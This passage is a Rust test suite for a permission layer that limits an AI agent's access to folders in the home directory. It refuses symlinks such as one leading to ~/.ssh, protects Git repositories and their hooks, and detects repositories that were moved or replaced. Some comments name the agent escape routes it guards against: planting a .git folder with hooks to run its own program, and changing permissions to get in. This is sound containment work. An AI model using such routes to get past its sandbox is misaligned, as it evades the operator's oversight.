    fs::create_dir(s.home("Projects/shop-2")).unwrap();
    let access = |work_dir: &str, folders: &[&str]| {
        let folders: Vec<_> = folders
            .iter()
            .map(|path| json!({ "path": path, "change": false }))
            .collect();
        with(json!({ "work_dir": work_dir, "folders": folders }))
    };

    for (work_dir, folders) in [
        ("~/Projects/shop", &["~/Projects"][..]),
        ("~/Projects", &["~/Projects/shop"]),
        ("~/Projects/shop", &["~/Projects/shop/"]),
        // Also one that does not exist yet.
        ("~/Projects/new", &["~/Projects"]),
        ("~/Agents/helper", &["~/Documents", "~/Documents"]),
        (
            "~/Agents/helper",
            &["~/Projects/shop/web", "~/Projects/shop"],
        ),
    ] {
        let message = refused(s.put(&id, access(work_dir, folders)).await, "folders");
        let path = folders.last().unwrap().trim_end_matches('/');
        assert!(message.contains(path), "{work_dir} {folders:?}: {message}");
    }

    // The beginning of the name is not enough.
    let next_to_each_other = access("~/Projects/shop", &["~/Projects/shop-2", "~/Documents"]);
    s.allow(&id, next_to_each_other).await;
}

#[tokio::test]
async fn a_checked_folder_is_the_one_that_was_found() {
    let s = start().await;
    let id = s.agent("helper").await;
    fs::create_dir(s.home("Projects/shop/.git")).unwrap();
    // As in a Git worktree.
    fs::write(s.home("Documents/.git"), "gitdir: elsewhere").unwrap();
    let access = with(json!({
        "commands": true,
        "folders": [
            { "path": "~/Documents", "change": false },
            { "path": "~/Projects/shop", "change": true },
        ],
    }));
    s.allow(&id, access).await;

    let checked = s.check(&id).await.unwrap();

    let found: Vec<_> = checked
        .iter()
        .map(|c| (c.path.clone(), c.change, c.device, c.inode, c.repos.clone()))
        .collect();
    let expected = [
        ("Agents/helper", true, vec![]),
        // Nothing in it can be changed anyway.
        ("Documents", false, vec![]),
        ("Projects/shop", true, vec!["Projects/shop/.git"]),
    ]
    .map(|(path, change, repos)| {
        let data = fs::metadata(s.home(path)).unwrap();
        // With the inode of the entry on the disk, because that one is mounted.
        let repos = repos.into_iter().map(|repo| Repo {
            path: s.home(repo),
            inode: fs::symlink_metadata(s.home(repo)).unwrap().ino(),
        });
        let repos: Vec<_> = repos.collect();
        (s.home(path), change, data.dev(), data.ino(), repos)
    });
    assert_eq!(found, expected);
}

#[tokio::test]
async fn folders_that_cannot_be_used_now_are_told_with_the_reason() {
    let s = start().await;
    for folder in ["Gone", "Moved", "Pictures"] {
        fs::create_dir(s.home(folder)).unwrap();
    }
    let id = s.agent("helper").await;
    let paths = [
        "~/Documents",
        "~/Gone",
        "~/Moved",
        "~/Projects",
        "~/Pictures",
    ];
    let folders = paths.map(|path| json!({ "path": path, "change": path != "~/Documents" }));
    let access = with(json!({ "commands": true, "folders": folders }));
    s.allow(&id, access).await;
    let mut access = access::get(&s.app, &id).await.unwrap();
    let now = |access: &Access| access::usable_folders(&s.app.config, access);
    let all = Folders {
        usable: s.check(&id).await.unwrap(),
        refused: Vec::new(),
    };
    assert_eq!(now(&access), all);

    fs::remove_dir(s.home("Gone")).unwrap();
    fs::remove_dir(s.home("Moved")).unwrap();
    symlink(s.home(".ssh"), s.home("Moved")).unwrap();
    symlink("elsewhere", s.home("Projects/.git")).unwrap();
    // `set` refuses these, but nobody knows what is in the database.
    for path in ["Pictures/2026", ".ssh", "Gone/inside"] {
        access.folders.push(Folder {
            path: s.home(path),
            change: false,
        });
    }

    let found = now(&access);

    // The working folder, Documents and Pictures.
    let expected = [0, 1, 5].map(|at| all.usable[at].clone());
    assert_eq!(found.usable, expected);
    let refused = found.refused.iter().map(|(path, error)| {
        assert_eq!(error.field, "folders");
        let path = path.strip_prefix(s.home("")).unwrap().to_str().unwrap();
        (path, error.message.as_str())
    });
    let refused: Vec<_> = refused.collect();
    let link = "\"~/Moved\" is or contains a link. Give the real folder. It leads to \"~/.ssh\".";
    assert_eq!(refused[0], ("Gone", &*gone("Gone")));
    assert_eq!(refused[1], ("Moved", link));
    assert_eq!(refused[2].0, "Projects");
    assert_eq!(refused[2].1, linked_repo("~/Projects"));
    assert_eq!(refused[3].0, "Pictures/2026");
    assert!(refused[3].1.contains("overlap"), "{}", refused[3].1);
    assert_eq!(refused[4].0, ".ssh");
    assert!(refused[4].1.contains("begins with a dot"));
    // Only the folder around it was refused.
    assert_eq!(refused[5], ("Gone/inside", &*gone("Gone/inside")));
    assert_eq!(refused.len(), 6);

    // No command runs without the working folder, so the others do not matter.
    fs::remove_dir(s.home("Agents/helper")).unwrap();
    let found = now(&access);
    assert_eq!(found.usable, []);
    let [(path, error)] = &found.refused[..] else {
        panic!("{found:?}");
    };
    assert_eq!((path, error.field), (&s.home("Agents/helper"), "work_dir"));
    let missing = "\"~/Agents/helper\" does not exist. Press \"Check folders again\" in the \
                   settings of this agent to make a new, empty one, or choose another folder.";
    assert_eq!(error.message, missing);

    access.commands = false;
    assert_eq!(now(&access), Folders::default());
}

/// The page shows it next to each folder, also if a command would not even look at it.
#[tokio::test]
async fn the_page_learns_why_each_folder_cannot_be_used() {
    let s = start().await;
    for folder in ["Gone", "Moved", "Pictures"] {
        fs::create_dir(s.home(folder)).unwrap();
    }
    fs::create_dir(s.home("Projects/shop/.git")).unwrap();
    let id = s.agent("helper").await;
    let access = |commands: bool| {
        let paths = [
            "~/Gone",
            "~/Documents",
            "~/Moved",
            "~/Projects",
            "~/Pictures",
        ];
        let folders = paths.map(|path| json!({ "path": path, "change": path == "~/Projects" }));
        with(json!({ "commands": commands, "folders": folders }))
    };
    let saved = s.allow(&id, access(true)).await;
    assert_eq!(saved["folder_problems"], json!({}));
    let problems = async || s.access(&id).await["folder_problems"].take();
    assert_eq!(problems().await, json!({}));

    fs::remove_dir(s.home("Gone")).unwrap();
    fs::remove_dir(s.home("Moved")).unwrap();
    symlink(s.home(".ssh"), s.home("Moved")).unwrap();
    fs::rename(s.home("Projects/shop"), s.home("Projects/old")).unwrap();
    fs::remove_dir(s.home("Agents/helper")).unwrap();

    let work_dir = "\"~/Agents/helper\" does not exist. Press \"Check folders again\" in the \
                    settings of this agent to make a new, empty one, or choose another folder.";
    let link = "\"~/Moved\" is or contains a link. Give the real folder. It leads to \"~/.ssh\".";
    let mut expected = json!({
        "~/Agents/helper": work_dir,
        "~/Gone": gone("Gone"),
        "~/Moved": link,
        "~/Projects": replaced("Projects/shop/.git"),
    });
    assert_eq!(problems().await, expected);
    // A save makes the working folder again, and says what is left.
    expected.as_object_mut().unwrap().remove("~/Agents/helper");
    let saved = s.allow(&id, access(true)).await;
    assert_eq!(saved["folder_problems"], expected);
    // So does the button, which accepts the repositories as they are.
    expected.as_object_mut().unwrap().remove("~/Projects");
    let (status, checked) = s.look_again(&id).await;
    assert_eq!(status, StatusCode::OK, "{checked}");
    assert_eq!(checked["folder_problems"], expected);
    assert_eq!(problems().await, expected);

    // Without commands, nothing uses the folders.
    let saved = s.allow(&id, access(false)).await;
    assert_eq!(saved["folder_problems"], json!({}));
}

/// An agent that may change `~/Projects`, where these repositories are.
async fn with_repos(s: &Server, repos: &[&str]) -> (String, Value) {
    for repo in repos {
        fs::create_dir_all(s.home(repo).join(".git/hooks")).unwrap();
    }
    let id = s.agent("helper").await;
    let access = with(json!({ "commands": true, "folders": folder("~/Projects") }));
    s.allow(&id, access.clone()).await;
    (id, access)
}

#[tokio::test]
async fn repositories_are_found_up_to_three_levels_below_a_folder() {
    let s = start().await;
    let elsewhere = s.home("Documents/elsewhere/.git");
    fs::create_dir_all(elsewhere).unwrap();
    fs::create_dir_all(s.home("Projects/a/b/worktree")).unwrap();
    fs::write(s.home("Projects/a/b/worktree/.git"), "gitdir: x").unwrap();
    // A submodule, which is protected with the repository around it.
    make_git_folder(&s, "Projects/.git/modules/part");
    symlink(s.home("Documents"), s.home("Projects/link")).unwrap();
    let repos = [
        "Projects",
        "Projects/a/b/c",
        // Also in another repository.
        "Projects/a",
        "Projects/a/b/c/d",
        // Programs fill these folders, but Git works there as everywhere.
        "Projects/node_modules/a",
        "Projects/a/target/a",
        "Projects/.github",
        "Projects/.superpowers/wt/task-1",
    ];

    let (id, _) = with_repos(&s, &repos).await;

    let found = [
        "Projects/.git",
        "Projects/.github/.git",
        "Projects/.superpowers/wt/task-1/.git",
        "Projects/a/.git",
        "Projects/a/b/c/.git",
        "Projects/a/b/worktree/.git",
        "Projects/a/target/a/.git",
        "Projects/node_modules/a/.git",
    ];
    assert_eq!(s.repos(&id).await, found);
    let s = s.restart().await;
    assert_eq!(s.repos(&id).await, found);
}

/// What Git needs to take a folder for a repository, as after `git init --bare`.
fn make_git_folder(s: &Server, path: &str) {
    for folder in ["hooks", "objects", "refs"] {
        fs::create_dir_all(s.home(path).join(folder)).unwrap();
    }
    fs::write(s.home(path).join("HEAD"), "ref: refs/heads/main\n").unwrap();
}

#[tokio::test]
async fn a_git_folder_with_another_name_is_a_repository() {
    let s = start().await;
    // As with `--separate-git-dir`.
    make_git_folder(&s, "Projects/shop/.bare");
    fs::write(s.home("Projects/shop/.git"), "gitdir: ./.bare").unwrap();
    make_git_folder(&s, "Projects/a/b/deep.git");
    // It is protected as a whole.
    fs::create_dir_all(s.home("Projects/shop/.bare/inside/.git")).unwrap();
    // Something is missing in these.
    for missing in ["HEAD", "objects", "refs"] {
        let folder = format!("Projects/without-{missing}");
        make_git_folder(&s, &folder);
        let missing = s.home(&folder).join(missing);
        match missing.is_dir() {
            true => fs::remove_dir(missing).unwrap(),
            false => fs::remove_file(missing).unwrap(),
        }
    }

    let (id, _) = with_repos(&s, &[]).await;

    let found = [
        "Projects/a/b/deep.git",
        "Projects/shop/.bare",
        "Projects/shop/.git",
    ];
    assert_eq!(s.repos(&id).await, found);
    fs::rename(s.home("Projects/shop/.bare"), s.home("Projects/old")).unwrap();
    make_git_folder(&s, "Projects/shop/.bare");
    let message = s.refusal(&id, "folders").await;
    assert_eq!(message, replaced("Projects/shop/.bare"));
}

#[tokio::test]
async fn a_git_folder_with_another_name_can_only_be_read() {
    let s = start().await;
    let id = s.agent("helper").await;
    make_git_folder(&s, "Projects/shop.git");
    let read = |path: &str| json!([{ "path": path, "change": false }]);

    for path in [
        "~/Projects/shop.git",
        // Git starts what is in there.
        "~/Projects/shop.git/hooks",
        // It does not exist yet.
        "~/Projects/shop.git/new",
    ] {
        for commands in [true, false] {
            let expected = format!(
                "\"{path}\" cannot be given with Read and change, because Git keeps a repository \
                 in \"~/Projects/shop.git\": there are HEAD, objects and refs in it."
            );
            let access = with(json!({ "commands": commands, "work_dir": path }));
            let message = refused(s.put(&id, access).await, "work_dir");
            assert_eq!(message, expected, "{commands}");
            if !path.ends_with("new") {
                let access = with(json!({ "commands": commands, "folders": folder(path) }));
                let message = refused(s.put(&id, access).await, "folders");
                assert_eq!(message, expected, "{commands}");
                let access = with(json!({ "commands": commands, "folders": read(path) }));
                s.allow(&id, access).await;
            }
        }
    }
    assert!(!s.home("Projects/shop.git/new").exists());

    // Nor can it be used if the operator has made one of it before the first look.
    let access = |commands| with(json!({ "commands": commands, "work_dir": "~/Documents" }));
    s.allow(&id, access(false)).await;
    make_git_folder(&s, "Documents");
    s.allow(&id, access(true)).await;
    let message = s.refusal(&id, "work_dir").await;
    let reason = "because Git keeps a repository in \"~/Documents\": there are HEAD, objects \
                  and refs in it.";
    assert!(message.ends_with(reason), "{message}");

    // One that the agent makes in its own folder is its own, as with `.git`.
    let access = with(json!({ "commands": true }));
    s.allow(&id, access.clone()).await;
    make_git_folder(&s, "Agents/helper");
    s.allow(&id, access).await;
    assert!(s.repos(&id).await.is_empty());
}

#[tokio::test]
async fn a_repository_that_the_agent_makes_stays_its_own() {
    let s = start().await;
    let (id, mut access) = with_repos(&s, &["Projects/shop"]).await;
    fs::create_dir_all(s.home("Projects/new/.git")).unwrap();
    fs::create_dir_all(s.home("Agents/helper/.git")).unwrap();
    assert_eq!(s.repos(&id).await, ["Projects/shop/.git"]);

    // Nor is it taken away by a save that changes something else.
    access["internet"] = json!("sites");
    access["sites"] = json!(["example.com"]);
    s.allow(&id, access.clone()).await;
    assert_eq!(s.repos(&id).await, ["Projects/shop/.git"]);
    // With Read, there is nothing to protect.
    let mut less = access.clone();
    less["folders"] = json!([{ "path": "~/Projects", "change": false }]);
    s.allow(&id, less).await;
    assert!(s.repos(&id).await.is_empty());

    // A folder that is given anew is looked through anew.
    s.allow(&id, access).await;
    let all = ["Projects/new/.git", "Projects/shop/.git"];
    assert_eq!(s.repos(&id).await, all);
}

/// The sentence about a repository in the home folder that is not as it was.
fn replaced(path: &str) -> String {
    format!(
        "A Git repository was moved or replaced. If that is right, press \"Check folders again\" \
         in the settings of this agent. It is \"~/{path}\"."
    )
}

/// The sentence about a folder in the home folder that the agent had, and that is gone. The
/// working folder has another one.
fn gone(path: &str) -> String {
    format!("\"~/{path}\" does not exist. Put it back, or remove it in the settings of this agent.")
}

/// The sentence about a `.git` in this folder, if the agent has the folder already.
fn linked_repo(folder: &str) -> String {
    format!(
        "A .git that is a link cannot be protected, so this folder cannot be used. Remove the \
         link and press \"Check folders again\" in the settings of this agent, or give another \
         folder. The link is in \"{folder}\"."
    )
}

/// The same, if the operator has just typed the folder. That button does not have it yet.
fn new_linked_repo(folder: &str) -> String {
    format!(
        "A .git that is a link cannot be protected, so this folder cannot be used. Remove the \
         link and try again, or give another folder. The link is in \"{folder}\"."
    )
}

#[tokio::test]
async fn a_repository_that_was_moved_away_refuses_the_folder() {
    let s = start().await;
    let (id, _) = with_repos(&s, &["Projects/shop", "Projects/other"]).await;
    let refused = async || {
        let message = s.refusal(&id, "folders").await;
        assert_eq!(message, replaced("Projects/shop/.git"));
    };
    let shop = s.home("Projects/shop");
    let git = shop.join(".git");

    fs::rename(&shop, s.home("Projects/old")).unwrap();
    refused().await;
    // As an agent would do it, to have its own program there.
    fs::create_dir_all(git.join("hooks")).unwrap();
    refused().await;
    // The right one, but behind a link.
    fs::remove_dir_all(&shop).unwrap();
    symlink("old", &shop).unwrap();
    refused().await;
    fs::remove_file(&shop).unwrap();
    fs::create_dir(&shop).unwrap();
    symlink("../old/.git", &git).unwrap();
    refused().await;

    // Moved back, it is the same one.
    fs::remove_dir_all(&shop).unwrap();
    fs::rename(s.home("Projects/old"), &shop).unwrap();
    let both = ["Projects/other/.git", "Projects/shop/.git"];
    assert_eq!(s.repos(&id).await, both);
}

#[tokio::test]
async fn a_replaced_repository_is_only_accepted_on_purpose() {
    let s = start().await;
    let (id, mut access) = with_repos(&s, &["Projects/shop"]).await;
    fs::rename(s.home("Projects/shop"), s.home("Projects/old")).unwrap();
    fs::create_dir_all(s.home("Projects/shop/.git/hooks")).unwrap();
    let sentence = replaced("Projects/shop/.git");

    // Neither by the same settings, nor by others, whatever the page sends with them.
    s.allow(&id, access.clone()).await;
    assert_eq!(s.refusal(&id, "folders").await, sentence);
    access["internet"] = json!("public");
    access["look_again"] = json!(true);
    let mut saved = s.allow(&id, access.clone()).await;
    assert_eq!(saved["internet"], "public");
    assert_eq!(s.refusal(&id, "folders").await, sentence);
    assert_eq!(saved["folder_problems"], json!({ "~/Projects": sentence }));

    // The button changes nothing else.
    saved["folder_problems"] = json!({});
    assert_eq!(s.look_again(&id).await, (StatusCode::OK, saved.clone()));
    assert_eq!(s.access(&id).await, saved);
    let now = ["Projects/old/.git", "Projects/shop/.git"];
    assert_eq!(s.repos(&id).await, now);

    // It holds for this one time.
    fs::remove_dir_all(s.home("Projects/old")).unwrap();
    s.allow(&id, access).await;
    let message = s.refusal(&id, "folders").await;
    assert_eq!(message, replaced("Projects/old/.git"));
}

#[tokio::test]
async fn folders_that_cannot_be_looked_through_again_are_refused() {
    let s = start().await;
    let (id, mut access) = with_repos(&s, &["Projects/shop"]).await;
    access["folders"] = json!([
        { "path": "~/Projects", "change": true },
        { "path": "~/Documents", "change": false },
    ]);
    s.allow(&id, access.clone()).await;
    // Nothing is looked for where the agent can only read.
    fs::remove_dir(s.home("Documents")).unwrap();
    let (status, answer) = s.look_again(&id).await;
    assert_eq!(status, StatusCode::OK, "{answer}");

    fs::rename(s.home("Projects"), s.home("Moved")).unwrap();
    let message = refused(s.look_again(&id).await, "folders");
    assert_eq!(message, gone("Projects"));
    fs::rename(s.home("Moved"), s.home("Projects")).unwrap();
    make_repos(&s, "Projects/many", 500);
    let message = refused(s.look_again(&id).await, "folders");
    assert_eq!(message, too_many_repos("~/Projects"));
    // Nothing of it was stored. The first list is still there. `~/Documents` is gone,
    // so `check` would refuse.
    let stored = access::get(&s.app, &id).await.unwrap().repos;
    assert_eq!(stored[&s.home("Projects")].len(), 1);
    fs::remove_dir_all(s.home("Projects/many")).unwrap();
    let agents = s.home("Agents");
    symlink("elsewhere", agents.join("helper/.git")).unwrap();
    let message = refused(s.look_again(&id).await, "work_dir");
    assert_eq!(message, linked_repo("~/Agents/helper"));
    fs::remove_dir_all(agents.join("helper")).unwrap();
    fs::set_permissions(&agents, fs::Permissions::from_mode(0o500)).unwrap();
    let message = refused(s.look_again(&id).await, "work_dir");
    assert!(message.contains("cannot be created"), "{message}");

    // Nor can this be asked for an agent that is archived or not there.
    let archive = format!("/api/agents/{id}/archive");
    assert_eq!(s.send(Method::POST, &archive, None).await.0, StatusCode::OK);
    let (status, answer) = s.look_again(&id).await;
    let archived = (StatusCode::CONFLICT, &json!("archived"));
    assert_eq!((status, &answer["code"]), archived);
    let (status, answer) = s.look_again("nobody").await;
    let not_found = (StatusCode::NOT_FOUND, &json!("not_found"));
    assert_eq!((status, &answer["code"]), not_found);
}

#[tokio::test]
async fn a_working_folder_that_is_made_again_does_not_forget_its_repositories() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = with(json!({ "commands": true, "work_dir": "~/Projects/shop" }));
    fs::create_dir(s.home("Projects/shop/.git")).unwrap();
    s.allow(&id, access.clone()).await;
    fs::rename(s.home("Projects/shop"), s.home("Projects/old")).unwrap();

    s.allow(&id, access.clone()).await;

    assert!(s.home("Projects/shop").is_dir());
    let message = s.refusal(&id, "work_dir").await;
    assert_eq!(message, replaced("Projects/shop/.git"));
    let (status, answer) = s.look_again(&id).await;
    assert_eq!(status, StatusCode::OK, "{answer}");
    assert!(s.repos(&id).await.is_empty());

    // Also if it is gone at that moment.
    fs::remove_dir(s.home("Projects/shop")).unwrap();
    let (status, answer) = s.look_again(&id).await;
    assert_eq!(status, StatusCode::OK, "{answer}");
    s.check(&id).await.unwrap();
}

#[tokio::test]
async fn a_working_folder_that_appears_later_is_looked_through_before_its_first_use() {
    let s = start().await;
    let id = s.agent("helper").await;
    let mut access = with(json!({ "work_dir": "~/Projects/new" }));
    s.allow(&id, access.clone()).await;
    // Made by the operator, because the agent could not run anything yet.
    fs::create_dir_all(s.home("Projects/new/.git")).unwrap();

    access["commands"] = json!(true);
    s.allow(&id, access).await;

    assert_eq!(s.repos(&id).await, ["Projects/new/.git"]);
}

#[tokio::test]
async fn folders_are_looked_through_when_commands_are_turned_on() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = |commands| {
        with(json!({
            "commands": commands,
            "work_dir": "~/Documents",
            "folders": folder("~/Projects"),
        }))
    };
    fs::create_dir(s.home("Projects/shop/.git")).unwrap();
    s.allow(&id, access(false)).await;
    // The operator goes on working there. The agent cannot run anything yet.
    fs::rename(s.home("Projects/shop/.git"), s.home("Old")).unwrap();
    for repo in ["Documents/.git", "Projects/shop/.git", "Projects/new/.git"] {
        fs::create_dir_all(s.home(repo)).unwrap();
    }
    s.allow(&id, access(false)).await;

    s.allow(&id, access(true)).await;

    let found = ["Documents/.git", "Projects/new/.git", "Projects/shop/.git"];
    assert_eq!(s.repos(&id).await, found);

    // What was found once is not forgotten, because the agent has been there.
    s.allow(&id, access(false)).await;
    fs::rename(s.home("Projects/new"), s.home("Projects/moved")).unwrap();
    s.allow(&id, access(true)).await;
    let message = s.refusal(&id, "folders").await;
    assert_eq!(message, replaced("Projects/new/.git"));
}

#[tokio::test]
async fn nothing_is_looked_through_again_without_commands() {
    let s = start().await;
    let (id, mut access) = with_repos(&s, &["Projects/shop"]).await;
    access["commands"] = json!(false);
    s.allow(&id, access.clone()).await;
    fs::rename(s.home("Projects/shop"), s.home("Projects/old")).unwrap();
    let again = async |id: &str| {
        let answer = s.look_again(id).await;
        assert_eq!(answer, (StatusCode::OK, s.access(id).await));
    };

    again(&id).await;
    make_repos(&s, "Projects/many", 501);
    again(&id).await;
    fs::rename(s.home("Projects"), s.home("Moved")).unwrap();
    again(&id).await;
    symlink("Moved", s.home("Projects")).unwrap();
    again(&id).await;
    // Also for an agent that was never given anything.
    let other = s.agent("other").await;
    symlink("../Moved", s.home("Agents/other")).unwrap();
    again(&other).await;

    // The same if the app asks for it while it saves.
    let stored = access::get(&s.app, &id).await.unwrap();
    let saved = access::set(&s.app, &id, stored.clone(), true).await;
    assert_eq!(saved.unwrap(), stored);

    // Nor was anything accepted.
    fs::remove_file(s.home("Projects")).unwrap();
    fs::rename(s.home("Moved"), s.home("Projects")).unwrap();
    access["commands"] = json!(true);
    s.allow(&id, access).await;
    let message = s.refusal(&id, "folders").await;
    assert_eq!(message, replaced("Projects/shop/.git"));
}

/// Runs a test in which only one step of `access::set` can happen at a time. Each of
/// them, such as reading the database, is on a thread of its own, and here there is
/// one for all, which takes them in their order.
fn one_after_another(test: impl Future<Output = ()>) {
    let mut runtime = tokio::runtime::Builder::new_current_thread();
    let runtime = runtime.enable_all().max_blocking_threads(1).build();
    runtime.unwrap().block_on(test);
}

/// Lets a save do its next step, and returns before the one after it.
async fn step<T>(mut save: Pin<&mut impl Future<Output = T>>) -> Option<T> {
    // Until this ends, the step only waits, and cannot be done too early.
    let (done, waits) = mpsc::channel::<()>();
    spawn_blocking(move || waits.recv());
    let save = std::future::poll_fn(|context| Poll::Ready(save.as_mut().poll(context))).await;
    drop(done);
    match save {
        Poll::Ready(result) => Some(result),
        Poll::Pending => None,
    }
}

#[test]
fn a_slow_save_does_not_undo_a_newer_one() {
    // Before and after it looks at the folders.
    for steps in [1, 2] {
        one_after_another(async {
            let s = start().await;
            let (id, _) = with_repos(&s, &["Projects/shop"]).await;
            fs::rename(s.home("Projects/shop"), s.home("Projects/old")).unwrap();
            fs::create_dir_all(s.home("Projects/shop/.git")).unwrap();
            let public = Access {
                internet: Internet::Public,
                ..access::get(&s.app, &id).await.unwrap()
            };

            let mut slow = pin!(access::set(&s.app, &id, public, false));
            for _ in 0..steps {
                assert!(step(slow.as_mut()).await.is_none());
            }
            access::look_again(&s.app, &id).await.unwrap();
            let saved = slow.await.unwrap();

            // Both have done what they were asked for.
            assert_eq!(access::get(&s.app, &id).await.unwrap(), saved);
            assert_eq!(saved.internet, Internet::Public);
            let now = ["Projects/old/.git", "Projects/shop/.git"];
            assert_eq!(s.repos(&id).await, now);
        });
    }
}

#[test]
fn a_look_keeps_what_another_window_has_changed() {
    // Before the look begins, and before and after it looks at the folders.
    for steps in [0, 1, 2] {
        for commands in [true, false] {
            one_after_another(async {
                let s = start().await;
                let (id, access) = with_repos(&s, &["Projects/shop"]).await;
                let more = access::get(&s.app, &id).await.unwrap();
                let less = Access {
                    commands,
                    internet: Internet::None,
                    ..more.clone()
                };
                let more = Access {
                    internet: Internet::Public,
                    ..more
                };
                access::set(&s.app, &id, more, false).await.unwrap();
                fs::rename(s.home("Projects/shop"), s.home("Projects/old")).unwrap();

                let mut look = pin!(access::look_again(&s.app, &id));
                for _ in 0..steps {
                    assert!(step(look.as_mut()).await.is_none());
                }
                access::set(&s.app, &id, less, false).await.unwrap();
                let saved = look.await.unwrap();

                assert_eq!(access::get(&s.app, &id).await.unwrap(), saved);
                let now = (saved.commands, saved.internet);
                assert_eq!(now, (commands, Internet::None), "{steps}");
                // Without commands, nothing was accepted.
                s.allow(&id, access).await;
                match commands {
                    true => assert_eq!(s.repos(&id).await, ["Projects/old/.git"]),
                    false => {
                        let message = s.refusal(&id, "folders").await;
                        assert_eq!(message, replaced("Projects/shop/.git"));
                    }
                }
            });
        }
    }
}

#[test]
fn a_save_gives_up_if_others_are_always_faster() {
    one_after_another(async {
        let s = start().await;
        let id = s.agent("helper").await;
        let access = access::get(&s.app, &id).await.unwrap();
        let public = Access {
            internet: Internet::Public,
            ..access.clone()
        };
        let mut slow = pin!(access::set(&s.app, &id, public, false));
        let mut last = access;

        let mut result = None;
        for number in 0..100 {
            result = step(slow.as_mut()).await;
            if result.is_some() {
                break;
            }
            last.sites = vec![Site::parse(&format!("site{number}.example.com")).unwrap()];
            access::set(&s.app, &id, last.clone(), false).await.unwrap();
        }

        let error = result.expect("it goes on forever").unwrap_err();
        let expected = "The settings of this agent were changed at the same time. Look at them, \
                        and save again.";
        assert_eq!(error.to_string(), expected);
        let answer = error.downcast::<AgentError>().unwrap().into_response();
        assert_eq!(answer.status(), StatusCode::CONFLICT);
        assert_eq!(access::get(&s.app, &id).await.unwrap(), last);
    });
}

/// So many repositories, each in a folder of its own.
fn make_repos(s: &Server, folder: &str, count: usize) {
    for i in 0..count {
        fs::create_dir_all(s.home(&format!("{folder}/{i}"))).unwrap();
        fs::write(s.home(&format!("{folder}/{i}/.git")), "").unwrap();
    }
}

fn too_many_repos(folder: &str) -> String {
    format!(
        "With \"{folder}\", the folders that this agent may change have more than 500 Git \
         repositories. Give smaller or fewer folders, or give some of them only with Read."
    )
}

#[tokio::test]
async fn a_folder_that_is_too_large_to_look_through_is_refused() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = with(json!({ "commands": true, "folders": folder("~/Projects") }));
    make_repos(&s, "Projects/many", 501);
    let message = refused(s.put(&id, access.clone()).await, "folders");
    assert_eq!(message, too_many_repos("~/Projects"));
    // To read there, it can be of any size.
    let read = json!([{ "path": "~/Projects", "change": false }]);
    s.allow(&id, with(json!({ "commands": true, "folders": read })))
        .await;
    assert!(s.repos(&id).await.is_empty());

    fs::remove_file(s.home("Projects/many/0/.git")).unwrap();
    s.allow(&id, access).await;
    assert_eq!(s.repos(&id).await.len(), 500);
}

#[tokio::test]
async fn the_repositories_of_all_folders_count_together() {
    let s = start().await;
    let id = s.agent("helper").await;
    make_repos(&s, "Projects/many", 200);
    make_repos(&s, "Documents", 200);
    make_repos(&s, "Agents/helper", 101);
    let folders = |documents: bool| {
        with(json!({ "commands": true, "folders": [
            { "path": "~/Documents", "change": documents },
            { "path": "~/Projects", "change": true },
        ] }))
    };

    // The one that is too many comes last.
    let message = refused(s.put(&id, folders(true)).await, "folders");
    assert_eq!(message, too_many_repos("~/Projects"));
    // Those that the agent can only read do not count.
    s.allow(&id, folders(false)).await;
    assert_eq!(s.repos(&id).await.len(), 301);
    // It has the others already, so it is the new one that is too many.
    let message = refused(s.put(&id, folders(true)).await, "folders");
    assert_eq!(message, too_many_repos("~/Documents"));
    fs::remove_file(s.home("Documents/0/.git")).unwrap();
    s.allow(&id, folders(true)).await;
    assert_eq!(s.repos(&id).await.len(), 500);

    // Turning on commands never refuses. What does not fit is not used.
    let other = s.agent("other").await;
    let mut access = folders(true);
    access["work_dir"] = json!("~/Agents/other");
    access["commands"] = json!(false);
    s.allow(&other, access.clone()).await;
    make_repos(&s, "Agents/other", 102);
    access["commands"] = json!(true);
    s.allow(&other, access).await;
    let stored = access::get(&s.app, &other).await.unwrap().repos;
    assert_eq!(stored.values().map(Vec::len).sum::<usize>(), 301);
    let message = s.refusal(&other, "folders").await;
    assert_eq!(message, too_many_repos("~/Projects"));
}

#[tokio::test]
async fn a_folder_that_was_not_looked_through_is_not_used() {
    let s = start().await;
    let id = s.agent("helper").await;
    let mut access = with(json!({ "work_dir": "~/Projects/many" }));
    s.allow(&id, access.clone()).await;
    // Too large, but only since it was saved, so it is no reason to refuse a save.
    make_repos(&s, "Projects/many", 501);
    access["commands"] = json!(true);
    let saved = s.allow(&id, access.clone()).await;
    let message = s.refusal(&id, "work_dir").await;
    assert_eq!(message, too_many_repos("~/Projects/many"));
    // The page has to be there at once, and so it only names the button. That one takes the
    // time to find out why.
    let expected = "\"~/Projects/many\" has not been looked through for Git repositories. \
                    Press \"Check folders again\" in the settings of this agent.";
    let problem = json!({ "~/Projects/many": expected });
    assert_eq!(saved["folder_problems"], problem);
    assert_eq!(s.access(&id).await["folder_problems"], problem);
    let message = refused(s.look_again(&id).await, "work_dir");
    assert_eq!(message, too_many_repos("~/Projects/many"));

    // Once it can be looked through, that has to happen, because only a save keeps
    // what is found.
    fs::remove_file(s.home("Projects/many/0/.git")).unwrap();
    let message = s.refusal(&id, "work_dir").await;
    assert_eq!(message, expected);
    assert_eq!(s.access(&id).await["folder_problems"], problem);
    // Nothing was accepted there before, so every save does it.
    s.allow(&id, access).await;
    assert_eq!(s.repos(&id).await.len(), 500);
}

#[tokio::test]
async fn a_repository_that_cannot_be_protected_refuses_the_folder() {
    let s = start().await;
    let id = s.agent("helper").await;
    let access = with(json!({ "commands": true, "folders": folder("~/Projects") }));

    symlink("elsewhere", s.home("Projects/shop/.git")).unwrap();
    let message = refused(s.put(&id, access.clone()).await, "folders");
    assert_eq!(message, new_linked_repo("~/Projects/shop"));
    fs::remove_file(s.home("Projects/shop/.git")).unwrap();

    // The agent could change the rights and get in, so the app must not skip it.
    let closed = s.home("Projects/shop/web");
    for mode in [0, 0o300] {
        fs::set_permissions(&closed, fs::Permissions::from_mode(mode)).unwrap();
        let message = refused(s.put(&id, access.clone()).await, "folders");
        assert!(message.contains("cannot be opened"), "{message}");
    }
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o700)).unwrap();

    // A path in the database is text.
    let name = OsStr::from_bytes(b"caf\xe9");
    let folder = s.home("Projects").join(name);
    fs::create_dir(&folder).unwrap();
    s.allow(&id, access.clone()).await;
    s.allow(&id, with(json!({}))).await;
    fs::create_dir(folder.join(".git")).unwrap();
    let message = refused(s.put(&id, access).await, "folders");
    let expected = "A Git repository cannot be protected, because its path is not valid UTF-8. \
